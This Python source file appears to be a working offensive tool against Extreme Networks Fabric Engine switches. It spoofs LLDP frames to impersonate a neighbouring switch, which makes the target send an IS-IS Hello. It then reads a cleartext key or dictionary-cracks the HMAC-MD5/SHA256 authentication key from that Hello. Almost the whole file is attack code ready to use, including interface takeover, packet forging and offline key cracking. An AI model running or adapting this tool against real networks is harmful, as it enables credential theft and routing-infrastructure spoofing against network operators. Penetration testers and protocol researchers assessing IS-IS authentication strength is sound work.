__version__ = "0.1.0"

import os
import shlex
import subprocess
import sys
import random
import socket
import hmac
import threading
from scapy.all import *
from scapy.contrib.lldp import *
from scapy.contrib.isis import *
from hashlib import sha256
from hashlib import md5

BLOCK_SIZE = 64 #B, in bytes, 64 for sha-256
HASH_LEN = 32 #L, in bytes, 32 for sha-256. L is the length of the hash, measured in octets rather than bits.
MD5_HASH_LEN = 16 #L, in bytes, 16 for HMAC-MD5 (RFC 5304).
OPAD = b"\x5c" * BLOCK_SIZE
IPAD = b"\x36" * BLOCK_SIZE
# APAD only applies to the RFC 5310 HMAC-SHA family. RFC 5304 HMAC-MD5 zeroes
# the Authentication Value field instead (see find_isis_key).
APAD = bytes.fromhex("878FE1F3") * (HASH_LEN // 4)  # to be repeated HASH_LEN/4 times = 8 times

# If auth.length = 17 then it's md5 ()
# If auth.length = 35 then it's sha-256 ()
# Type is always 10 (0a), then length, then hash function (03 for sha256, 54 (36) for md5)
# For type sha256 only, keyid is coded on 2 bytes before the hash itself

# The setcap command below cannot be run from inside the running process (the
# capability only takes effect on the next launch), so it is checked at startup
# by check_raw_caps() instead of being part of the interface takeover.
def setcap_cmd() -> str:
    return (f"sudo setcap cap_net_raw,cap_net_admin+eip "
            f"{shlex.quote(os.path.realpath(sys.executable))}")

# Verify the running Python binary holds raw-socket capabilities.
# Opening an AF_PACKET raw socket needs CAP_NET_RAW on Linux; if it is missing
# we get PermissionError. Returns True when the caps are available.
def check_raw_caps() -> bool:
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0)
        s.close()
    except PermissionError:
        print("Missing raw-socket capabilities on the Python interpreter.")
        print("Grant them once (then re-run this script) with:")
        print("    " + setcap_cmd())
        return False
    return True

# Take over the network interface so scapy can sniff/inject raw frames.
# Linux only. The commands are batched into a single sudo call (one password
# prompt); on failure, the specific command that failed is reported.
def prepare_interface(iface: str) -> None:
    commands = [
        # Hand the interface over from NetworkManager to us.
        ["nmcli", "dev", "set", iface, "managed", "no"],
        # Drop any addresses so the kernel does not answer on our behalf.
        ["ip", "addr", "flush", "dev", iface],
        # Silence IPv6 autoconfiguration on the interface.
        ["sysctl", "-w", f"net.ipv6.conf.{iface}.disable_ipv6=1"],
        # Bring the interface up.
        ["ip", "link", "set", iface, "up"],
    ]

    lines = []
    for cmd in commands:
        rendered = shlex.join(cmd)
        # On failure, print which command failed and stop the batch.
        lines.append(f"{rendered} || {{ echo \"FAILED: {rendered}\" >&2; exit 1; }}")
    # Stop local daemons that would emit their own LLDP/mDNS traffic.
    # Tolerated: a missing service must not abort the takeover.
    lines.append("systemctl stop lldpd avahi-daemon 2>/dev/null || true")

    script = "\n".join(lines)
    result = subprocess.run(["sudo", "bash", "-c", script])
    if result.returncode != 0:
        raise RuntimeError(
            "Interface takeover failed (see the FAILED line above).")


# Derive the 5th byte of the target MAC address. Keep the MAC vendor and the last byte to 00.
def derive_mac(input: str) -> str:
    parts = input.split(":")
    parts[4] = f"{random.randint(0, 255):02x}"
    new_mac = ":".join(parts)
    return new_mac

# Derive the last byte of the target IP address.
def derive_ip(input: bytes) -> bytes:
    # TODO : Ensure the random value is not the input value (low chance but...)
    parts = list(input)
    parts[3] = random.randint(1, 254)
    new_ip = bytes(parts)
    return new_ip

# Derive systemid field
def derive_autosense(input: bytes) -> bytes:
    return input[:3] + os.urandom(6) + input[-10:]

# Nortel/Avaya NDP auto-discovery multicast (Segment Hello 01:00:81:00:01:00 and
# FlatNet Hello 01:00:81:00:01:01). When auto-sense runs without authentication,
# the switch keeps emitting these NDP hellos and never sends an IS-IS Hello.
NDP_AUTOSENSE_PREFIX = "01:00:81:00:01"
def is_ndp_autosense(packet: Packet) -> bool:
    return packet.dst.lower().startswith(NDP_AUTOSENSE_PREFIX)

# Derive received LLDP packet and send it back.
# The crafted frame is sent repeatedly (~1s apart, up to `count` times) to keep
# the target emitting ISIS Hellos, but stops immediately once stop_event is set
# (i.e. as soon as the ISIS Hello is captured). Runs in a background thread so
# the sniff loop stays free to receive that Hello.
def send_lldp(packet: Packet, iface, stop_event=None, log=print, count=10):
    src_mac = packet[0].getlayer(LLDPDUChassisID).id
    src_ip = packet[0].getlayer(LLDPDUManagementAddress).management_address
    src_fa = packet[0].getlayer(LLDPDUGenericOrganisationSpecific, 1)
    src_autosense = packet[0].getlayer(LLDPDUGenericOrganisationSpecific, 2)

    #packet[0].layers()
    #print("###############################")
    #packet.show()
    #print(lastlayer(packet[0]))
    #print(packet[0].lastlayer)
    #print(type(src_mac))
    #print(mac2str(src_mac))
    #print(src_mac)
    #print(socket.inet_ntoa(src_ip))
    #print(list(src_org))
    #print("FA show")
    #print(type(src_fa))
    #src_fa.show()
    #print(src_fa.data[:-10])
    #print("Autosense show")
    #src_autosense.show()
    #print("###############################")

    #packet[0].getlayer(LLDPDUManagementAddress).show()
    #print(packet[0].getlayer(LLDPDUChassisID).id)
    
    # Derive target MAC address' 5th byte. Keep MAC vendor intact
    new_mac = derive_mac(src_mac)
    # Derive target IP address' 4th byte.
    new_ip = derive_ip(src_ip)

    # print(new_mac)
    # print(mac2str(new_mac))
    # print(src_fa.data)
    # print(new_fa)
    #print(socket.inet_ntoa(new_ip))
    pkt_to_send=packet[0]
    pkt_to_send[Ether].src = new_mac[:-2] + "08" # Force non-base MAC address in the ether field only
    pkt_to_send[LLDPDUChassisID].id = new_mac
    pkt_to_send[LLDPDUManagementAddress].management_address = new_ip

    # FA and auto-sense are both OrganisationSpecific fields by scapy. The only way for now to differentiate them is the org_code used.
    # Pure static IS-IS configs carry no FA / auto-sense payload: derive only
    # the ones actually present so a missing payload is skipped, not fatal.
    REPLACEMENTS = {}
    if src_fa is not None:
        # Derive target Fabric Attach payload with new MAC address
        REPLACEMENTS[1037] = src_fa.data[:-10] + mac2str(new_mac) + bytearray(b'\x00\x00\x00\xc8')
    if src_autosense is not None:
        # Derive target Auto-sense payload with new systemid.
        REPLACEMENTS[14189670] = derive_autosense(src_autosense.data)
    for layer in pkt_to_send.iterpayloads():
        if isinstance(layer, LLDPDUGenericOrganisationSpecific) and layer.org_code in REPLACEMENTS:
            layer.data = REPLACEMENTS[layer.org_code]
    # if pkt_to_send[LLDPDUGenericOrganisationSpecific:1].org_code == 1037 :
    #     pkt_to_send[LLDPDUGenericOrganisationSpecific:1].data = new_fa
    # if pkt_to_send[LLDPDUGenericOrganisationSpecific:2].org_code == 14189670 :
    #     pkt_to_send[LLDPDUGenericOrganisationSpecific:2].data = new_autosense

    #pkt_to_send.show()
    # TODO : Check packet conformity before sending ?
    #wrpcap(filename="Wireshark_captures/output_lldp.pcapng",pkt=pkt_to_send)

    # Send one frame at a time so we can stop between sends as soon as the ISIS
    # Hello is received. verbose=False suppresses scapy's "Sent N packets" line.
    for i in range(count):
        if stop_event is not None and stop_event.is_set():
            break
        sendp(pkt_to_send, iface=iface, verbose=False)
        log(f"Sent LLDP packet ({i + 1}/{count}).")
        # Wait ~1s before the next send, but break early if the Hello arrives.
        if stop_event is not None and stop_event.wait(1):
            break

# Compute Ko, First-Hash and Second-Hash.
# hashmod/hash_len select the algorithm: sha256/HASH_LEN for RFC 5310 HMAC-SHA256,
# md5/MD5_HASH_LEN for RFC 5304 HMAC-MD5.
def get_hash(key: bytes, isis_text: bytes, hashmod=sha256, hash_len: int = HASH_LEN) -> bytes:
    # "Ko is always L octets long" so here Ko is alway hash_len octets long.
    # First-Hash = H(Ko XOR Ipad || (IS-IS PDU))
    # Second-Hash = H(Ko XOR Opad || First-Hash)
    if len(key) > hash_len:
        key = hashmod(key).digest()
    return hmac.new(key, isis_text, hashmod).digest()

# Extract received hash and compare with computed hashes from dictionnary list
def find_isis_key(packet: Packet, dict_param):
    #print(packet[0].original.hex())
    auth_tlv = packet[0].getlayer(ISIS_AuthenticationTlv)
    f_key = None

    # Step -1 : No Authentication TLV at all -> the Hello is unauthenticated.
    if auth_tlv is None:
        return "none", None

    t_password = auth_tlv.password  # authentication value (everything after authtype byte)

    # Step 0 : Cleartext authentication (authtype 1). No hashing is used, so the
    # Authentication Value field carries the key in the clear: return it as-is.
    if auth_tlv.authtype == 1:
        return "cleartext", t_password

    # Step 1 : Select the authentication scheme from the authentication value length.
    # RFC 5310 HMAC-SHA256 : 2-byte Key ID + 32-byte digest = 34 octets.
    # RFC 5304 HMAC-MD5    : 16-byte digest, no Key ID       = 16 octets.
    if len(t_password) == 2 + HASH_LEN:
        scheme = "HMAC-SHA256"
        hashmod, hash_len = sha256, HASH_LEN
        t_key = t_password[:2]   # keep original keyID
        t_hash = t_password[2:]  # received digest
        # RFC 5310 : blank the digest with APAD, keep the Key ID untouched.
        auth_value = t_key + APAD
    elif len(t_password) == MD5_HASH_LEN:
        scheme = "HMAC-MD5"
        hashmod, hash_len = md5, MD5_HASH_LEN
        t_hash = t_password      # received digest (no Key ID in RFC 5304)
        # RFC 5304 : the Authentication Value field is zeroed before computing.
        auth_value = b"\x00" * MD5_HASH_LEN
    else:
        # Not cleartext, not HMAC-MD5, not HMAC-SHA256: nothing we can do.
        return "unknown", None

    # Step 2 : the HMAC is computed over the whole PDU; scapy must roundtrip it.
    assert bytes(packet[ISIS_CommonHdr]) == packet[ISIS_CommonHdr].original

    # Step 3 : Blank the Authentication Value field in place. Its length is
    # unchanged, so the overall PDU size (and any Hello padding) is preserved.
    auth_tlv.password = auth_value
    #print("###########################################################################")
    #print(raw(packet[0]).hex())

    # Step 4 : For each dict entry, evaluate hash d_hash, against captured hash t_hash
    computed_packet = bytes(packet[ISIS_CommonHdr])

    # Gather every dictionary file from the provided folder.
    dict_files = sorted(
        entry.path
        for entry in os.scandir(dict_param)
        if entry.is_file()
    )
    if not dict_files:
        raise ValueError(f"No dictionnary found in folder: {dict_param}")

    for dict_file in dict_files:
        with open(dict_file, 'rb') as my_dict:
            for key in my_dict:
                d_hash = get_hash(key.rstrip(b"\n"), computed_packet, hashmod, hash_len)
                if t_hash == d_hash:
                    f_key = key;
                    break;
        if f_key is not None:
            break
    return scheme, f_key

# Listen to network interface, capture LLDP and ISIS packets only, find the ISIS key
# Script assume target switch is Extreme Networks running Fabric Engine with auto-sense
def main():
    # A single sniffer to capture both LLDP and ISIS.
    # On the first LLDP from the target, impersonate a switch and send a LLDP packet to trigger the ISIS Hello;
    # On the ISIS Hello from the target, dissect the packet and find the key.
    # Forming ISIS adjacency from virtual VOSS switch is outside the scope of this script for now...
    state = {}

    if len(sys.argv) != 3:
        print("Script usage : script.py <network interface> <dictionnaries folder>")
        print("List available interface names on Linux with: ip link show")
        return 1
    iface = sys.argv[1]
    dict_param = sys.argv[2]

    # Raw-socket capabilities are required to sniff/inject; bail early if absent.
    if not check_raw_caps():
        return 1

    # Linux-only interface takeover before we start sniffing/injecting.
    prepare_interface(iface)

    i_mac = get_if_hwaddr(iface)



    # Step messages and the live in-place counters share stdout, so serialise
    # them. log() clears the current in-place line, then prints on its own line.
    print_lock = threading.Lock()
    def log(msg):
        with print_lock:
            print("\r\033[K" + msg, flush=True)  # \r + clear-to-EOL wipes the counter line

    # Set as soon as the ISIS Hello is captured, to stop the LLDP sender early.
    stop_sending = threading.Event()

    def handle(pkt):
        # LLDP from the target -> impersonate a switch to trigger the ISIS Hello.
        # Keep received state in state to only trigger the send_lldp() once
        if pkt.haslayer(LLDPDU) and not state.get("lldp_sent"):
            log("Received LLDP packet.")
            state["lldp_sent"] = True
            # Send LLDP in the background so the sniff loop stays free to catch
            # the ISIS Hello; the sender stops as soon as stop_sending is set.
            state["sender"] = threading.Thread(
                target=send_lldp,
                args=(pkt, iface, stop_sending, log),
                daemon=True,
            )
            state["sender"].start()
        # ISIS Hello back from the target
        elif pkt.haslayer(ISIS_CommonHdr):
            log("Received ISIS Hello packet.")
            state["isis"] = pkt
            stop_sending.set()  # stop sending LLDP immediately
        # Auto-sense NDP hello: seen when auto-sense runs without authentication.
        # Just record it so we can report a meaningful result if no ISIS arrives.
        elif is_ndp_autosense(pkt) and not state.get("ndp_seen"):
            log("Received auto-sense NDP hello (no IS-IS authentication in use).")
            state["ndp_seen"] = True

    LISTEN_TIMEOUT = 30  # seconds; Maximum LLDP timer

    # Live countdown so the user sees the script is waiting for LLDP/ISIS.
    # Runs in a background thread and is stopped as soon as sniff() returns.
    stop_countdown = threading.Event()
    def countdown():
        for remaining in range(LISTEN_TIMEOUT, 0, -1):
            if stop_countdown.is_set():
                break
            with print_lock:
                print(f"\r\033[KListening for LLDP/ISIS Hello packets... {remaining:2d}s remaining",
                      end="", flush=True)
            stop_countdown.wait(1)
        with print_lock:
            print()  # end the countdown line

    countdown_thread = threading.Thread(target=countdown, daemon=True)
    countdown_thread.start()

    # keep LLDP, ISIS and auto-sense NDP hellos; ignore our own frame; stop as
    # soon as ISIS is caught.
    sniff(
        iface=iface,
        lfilter=lambda p: p.src != i_mac
            and (p.haslayer(LLDPDU) or p.haslayer(ISIS_CommonHdr) or is_ndp_autosense(p)),
        prn=handle,
        stop_filter=lambda p: "isis" in state,
        timeout=LISTEN_TIMEOUT,  # timeout if no LLDP/ISIS Hello is received in time
    )

    # sniff() returned (ISIS caught or timeout): stop the countdown and the
    # LLDP sender if it is still running (e.g. on timeout with no ISIS Hello).
    stop_countdown.set()
    countdown_thread.join()
    stop_sending.set()
    if state.get("sender") is not None:
        state["sender"].join()

    if "isis" not in state:
        if state.get("ndp_seen"):
            print("Auto-sense is active but no IS-IS Hello was received: the "
                  "adjacency uses no authentication (no key to recover).")
        else:
            print("No ISIS Hello captured within timeout.")
        return

    # Retrieving the key can take a while (large dictionaries), so show a live
    # elapsed-time counter in a background thread while find_isis_key() runs.
    stop_retrieval = threading.Event()
    def retrieval_progress():
        start = time.time()
        while not stop_retrieval.is_set():
            with print_lock:
                print(f"\r\033[KRetrieving the key... {int(time.time() - start)}s elapsed",
                      end="", flush=True)
            stop_retrieval.wait(1)
        with print_lock:
            print()  # end the elapsed-time line

    retrieval_thread = threading.Thread(target=retrieval_progress, daemon=True)
    retrieval_thread.start()
    try:
        scheme, f_key = find_isis_key(state["isis"], dict_param)
    finally:
        stop_retrieval.set()
        retrieval_thread.join()

    if scheme == "none":
        print("No authentication is used on this IS-IS adjacency (no key to recover).")
    elif scheme == "unknown":
        print("Unknown authentication mechanism (neither MD5, nor SHA-256, nor plaintext)")
    elif f_key:
        if scheme == "cleartext":
            print("Cleartext key (no hashing): ", f_key.decode())
        else:
            print(f"Recovered {scheme} key: ", f_key.decode())
    else:
        print(f"Key not found, try another dictionnary. Authentication used is {scheme}")


if __name__ == "__main__":
    main()